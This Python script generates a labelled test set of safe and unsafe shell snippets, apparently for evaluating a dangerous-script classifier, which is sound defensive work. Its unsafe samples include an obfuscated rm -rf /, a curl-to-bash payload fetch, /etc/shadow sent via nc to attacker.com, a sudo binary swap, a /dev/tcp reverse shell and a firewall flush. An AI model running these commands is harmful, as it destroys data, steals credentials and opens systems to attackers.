import json
import random

# Seed different from training (42) to ensure it's truly "unseen"
UNSEEN_SEED = 99
random.seed(UNSEEN_SEED)

# Adversarial samples for the unseen test set
UNSEEN_SAMPLES = [
    # Complex Safe
    {"script_content": "#!/bin/bash\n# Complex backup rotation\nfind /backups -type f -mtime +30 -delete\necho 'Cleanup done'", "label": "safe"},  # noqa: E501
    {"script_content": "#!/bin/bash\n# CI/CD variable check\nif [[ -z \"$CI_COMMIT_SHA\" ]]; then\n  export DEPLOY_ENV='dev'\nelse\n  export DEPLOY_ENV='prod'\nfi", "label": "safe"},  # noqa: E501
    {"script_content": "echo \"rm -rf /\" # This is just a comment in a string", "label": "safe"},
    {"script_content": "cat <<EOF > test.sh\nrm -rf /tmp/test\nEOF", "label": "safe"},
    {"script_content": "#!/bin/bash\n# Monitoring disk IO\niostat -xz 1 10 | awk '{print $NF}'", "label": "safe"},  # noqa: E501
    
    # Complex Unsafe (Obfuscated / Indirect)
    {"script_content": "#!/bin/bash\n# Obfuscated deletion\n$(echo 'cm0gLXJmIC8=' | base64 -d)", "label": "unsafe"},  # noqa: E501
    {"script_content": "python3 -c 'import os; os.system(\"rm -rf /\")'", "label": "unsafe"},
    {"script_content": "bash -c \"$(curl -fsSL http://malicious.io/payload.sh)\"", "label": "unsafe"},  # noqa: E501
    {"script_content": "cat /etc/shadow | nc attacker.com 4444", "label": "unsafe"},
    {"script_content": "mv /usr/bin/sudo /usr/bin/sudo_bak && mv /tmp/fake_sudo /usr/bin/sudo", "label": "unsafe"},  # noqa: E501
    
    # Subtle Semantics
    {"script_content": "echo \"dangerous command\" | bash", "label": "unsafe"},
    {"script_content": "echo \"dangerous command\" > /dev/null", "label": "safe"},
    {"script_content": "exec 5<>/dev/tcp/10.0.0.1/443; cat <&5 | while read line; do $line 2>&5 >&5; done", "label": "unsafe"},  # noqa: E501
    {"script_content": "iptables -F && iptables -P INPUT ACCEPT", "label": "unsafe"}, # Disabling firewall entirely  # noqa: E501
]

def generate_unseen_dataset(n=100):
    dataset = []
    for _ in range(n):
        sample = random.choice(UNSEEN_SAMPLES).copy()
        # Add slight variations to content
        lines = sample["script_content"].split('\n')
        lines.append(f"# Unseen salt {random.randint(1000, 9999)}")
        sample["script_content"] = '\n'.join(lines)
        dataset.append(sample)
    
    random.shuffle(dataset)
    return dataset

if __name__ == "__main__":
    n = 500
    data = generate_unseen_dataset(n)
    with open('unseen_test.jsonl', 'w') as f:
        for entry in data:
            f.write(json.dumps(entry) + '\n')
    print(f"Generated {n} adversarial samples in unseen_test.jsonl (Seed: {UNSEEN_SEED})")
